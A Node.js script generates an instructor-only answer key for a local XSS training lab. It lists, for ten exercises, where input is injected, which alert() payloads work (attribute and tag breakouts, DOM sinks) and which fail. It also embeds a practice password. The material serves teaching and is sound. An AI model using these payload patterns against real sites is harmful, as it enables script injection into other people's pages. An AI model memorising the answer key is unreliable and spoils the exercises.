/**
 * Генерирует DOCS/practice1-full.txt — payloads (часть A) + ответы на все вопросы (часть B).
 * node scripts/gen-practice1-full.js
 */

const fs = require("fs");
const path = require("path");

const P1R = require("../practice1-research");
const practiceJs = fs.readFileSync(path.join(__dirname, "../practice.js"), "utf8");
const block = practiceJs.slice(
  practiceJs.indexOf("const PRACTICE1 = ["),
  practiceJs.indexOf("PRACTICE1.forEach")
);
const titles = [...block.matchAll(/n: (\d+),\s*\n\s*title: "([^"]+)"/g)].map((m) => [
  Number(m[1]),
  m[2],
]);

const TASKS = {
  1: {
    type: "Stored XSS",
    sink: "форма «О себе» (POST bio) → <div class=\"practice-card__bio\"> без экранирования",
    discover: "Network после Submit → POST /practice/1/1/save, поле bio",
    works: [
      "<img src=x onerror=alert('p1-1')>",
      "<script>alert(1)</script>",
      "<svg onload=alert(1)>",
    ],
    wont: [
      "');alert(1);// — выход из JS-строки, здесь HTML-контекст",
      "?tag=, ?code=, #city= — таких параметров нет",
      "javascript:alert(1) текстом — без <a href> не сработает",
    ],
    check: "Отправить форму → F5 → alert у всех, кто откроет страницу.",
  },
  2: {
    type: "Reflected XSS",
    sink: "?tag= → «Тег на складе» в <strong> (.tag-line)",
    discover: "Elements → href ссылки SKU-1001 → ?tag=…; или Network после клика",
    works: ["/practice/1/2?tag=<img src=x onerror=alert('p1-2')>"],
    wont: [
      "POST — только GET и query в URL",
      "#city= — hash сервер не отражает",
      "javascript:alert(1) в ?tag= — внутри <strong> это текст",
    ],
    check: "Открыть URL с payload — alert сразу, без F5.",
  },
  3: {
    type: "Stored XSS",
    sink: "поле «Имя» → title=\"…\" без экранирования; «Телефон» безопасен",
    discover: "Network POST → name, phone; Elements → title у .contact-row__name",
    works: ['"><img src=x onerror=alert(\'p1-3\')>', '" onmouseover="alert(\'p1-3\')" x="'],
    wont: [
      "<script>alert(1)</script> в имени — в title не выполняется как страница",
      "<img …> без закрывающей кавычки \"",
      "payload только в «Телефон» — там escapeHtml",
    ],
    check: "POST → F5 → XSS при наведении или сразу в DOM.",
  },
  4: {
    type: "Reflected XSS",
    sink: "?link= → href у a.invite-link",
    discover: "Elements → href ссылок «Daily standup» / «Demo day» → ?link=…",
    works: [
      "/practice/1/4?link=javascript:alert('p1-4')  (нужен клик)",
      '/practice/1/4?link="><img src=x onerror=alert(\'p1-4\')>  (alert сразу)',
    ],
    wont: [
      "<script>…</script> в ?link= — внутри href, не HTML-страница",
      "?tag= — нужен ?link=",
    ],
    check: "javascript: — клик по «Перейти»; img — alert при загрузке.",
  },
  5: {
    type: "DOM-XSS",
    sink: "hash #city= → innerHTML в #p15-out",
    discover: "Elements → href «New York» → #city=…; hash не в Network",
    works: ["/practice/1/5#city=<img src=x onerror=alert('p1-5')>"],
    wont: [
      "<script>…</script> — innerHTML не запускает <script>",
      "?tag=, ?code= — читается только #city=",
    ],
    check: "Открыть URL с hash — alert без участия сервера в hash.",
  },
  6: {
    type: "Stored XSS",
    sink: "«Заголовок» escapeHtml; «Текст» → .board-post__body сырой HTML",
    discover: "Network POST title+body; Elements h3 vs .board-post__body",
    works: ["Заголовок: любой текст", "Текст: <img src=x onerror=alert('p1-6')>"],
    wont: [
      "<script> в заголовок — виден как &lt;script&gt;",
      "payload только в заголовок",
    ],
    check: "POST → F5 → alert из тела объявления.",
  },
  7: {
    type: "Reflected XSS",
    sink: "?promo= → value=\"…\" у input.coupon-field",
    discover: "Elements → href «SAVE10» → ?promo=…; input value в Ctrl+U",
    works: [
      '/practice/1/7?promo=" onfocus=alert(\'p1-7\') autofocus="',
      '/practice/1/7?promo="><img src=x onerror=alert(\'p1-7\')>',
    ],
    wont: [
      "<img onerror> без \" — текст внутри value",
      "<script> — внутри value не выполняется",
      "?code= / ?tag= — нужен ?promo=",
    ],
    check: "Открыть URL с payload — alert сразу (autofocus или img).",
  },
  8: {
    type: "Stored XSS",
    sink: "POST nick → onmouseover=\"pulse('…')\"",
    discover: "Network POST; Elements .team-chip onmouseover vs текст",
    works: ["');alert('p1-8');//", "' onmouseover=alert('p1-8') x='"],
    wont: [
      "<script>alert(1)</script> — строка внутри pulse('…')",
      "<img onerror> — не HTML, а JS-строка в атрибуте",
    ],
    check: "POST → F5 → навести на чип (если onmouseover payload).",
  },
  9: {
    type: "DOM-XSS (document.write)",
    sink: "?code= → document.write('<textarea>…Статус: '+code…</textarea>')",
    discover: "Elements → href «Заказ ORD-771» → ?code=…; Ctrl+U → <script> с document.write",
    works: [
      "/practice/1/9?code=</textarea><img src=x onerror=alert('p1-9')>",
      "/practice/1/9?code=</textarea><script>alert('p1-9')</script>",
    ],
    wont: [
      "<img src=x onerror=…> без </textarea> — внутри textarea это текст",
      "<script>alert(1)</script> без </textarea> — не выполняется",
      "alert(1) без HTML — текст «Статус: alert(1)»",
      "#city= — нужен ?code= в query",
      "F5 без ?code= — payload пропадает",
    ],
    check: "Сначала закрыть textarea (</textarea>), потом HTML — alert при загрузке.",
  },
  10: {
    type: "DOM-XSS (live preview)",
    sink: "textarea #p110-in → innerHTML #p110-preview",
    discover: "Elements → Event Listeners на textarea; Network пустой при вводе",
    works: ["<img src=x onerror=alert('p1-10')>", "<svg onload=alert('p1-10')>"],
    wont: [
      "<script>alert(1)</script> — innerHTML не выполняет <script>",
      "F5 — текст не сохраняется на сервере",
      "?code=, ?tag= — источник только textarea",
    ],
    check: "Ввести в textarea — alert сразу, без Submit.",
  },
};

let out = "";
out += "ПРАКТИКА 1 — полный разбор для преподавателя\n";
out += "Payloads (часть A) + ответы на все вопросы (часть B)\n";
out += "Только для преподавателя. Студентам не выкладывать.\n\n";
out += "Пароль: xss56789\n";
out += "Сайт: http://localhost:3847/practice/1\n\n";
out += "=".repeat(70) + "\n\n";

for (const [n, title] of titles) {
  const meta = TASKS[n];
  const qa = P1R[n] || [];
  out += `ЗАДАНИЕ ${n} — ${title}\n`;
out += "-".repeat(70) + "\n\n";
  out += `Страница:  http://localhost:3847/practice/1/${n}\n`;
  out += `Тип:       ${meta.type}\n`;
  out += `Куда попадает ввод: ${meta.sink}\n`;
  out += `Как найти точку входа (браузер): ${meta.discover}\n\n`;

  out += "ЧАСТЬ A — EXPLOIT (payloads)\n\n";
  out += "  Рабочие варианты:\n";
  for (const p of meta.works) out += `    • ${p}\n`;
  out += "\n  Обычно не подходит:\n";
  for (const w of meta.wont) out += `    • ${w}\n`;
  out += `\n  Как проверить: ${meta.check}\n\n`;

  out += "ЧАСТЬ B — ВОПРОСЫ И ОТВЕТЫ\n\n";
  qa.forEach((item, i) => {
    out += `  Вопрос ${i + 1}:\n  ${item.q}\n\n`;
    out += `  Ответ:\n  ${item.a}\n\n`;
    if (item.note) out += `  Пояснение:\n  ${item.note}\n\n`;
  });
  out += "=".repeat(70) + "\n\n";
}

out += "Сброс Stored: кнопка «Очистить» на каждом задании или /practice/1 (вся практика).\n";
out += "Источник вопросов: practice1-research.js | перегенерация: node scripts/gen-practice1-full.js\n";

const outPath = path.join(__dirname, "../DOCS/practice1-full.txt");
fs.writeFileSync(outPath, out);
console.log("Written", outPath, fs.statSync(outPath).size, "bytes");
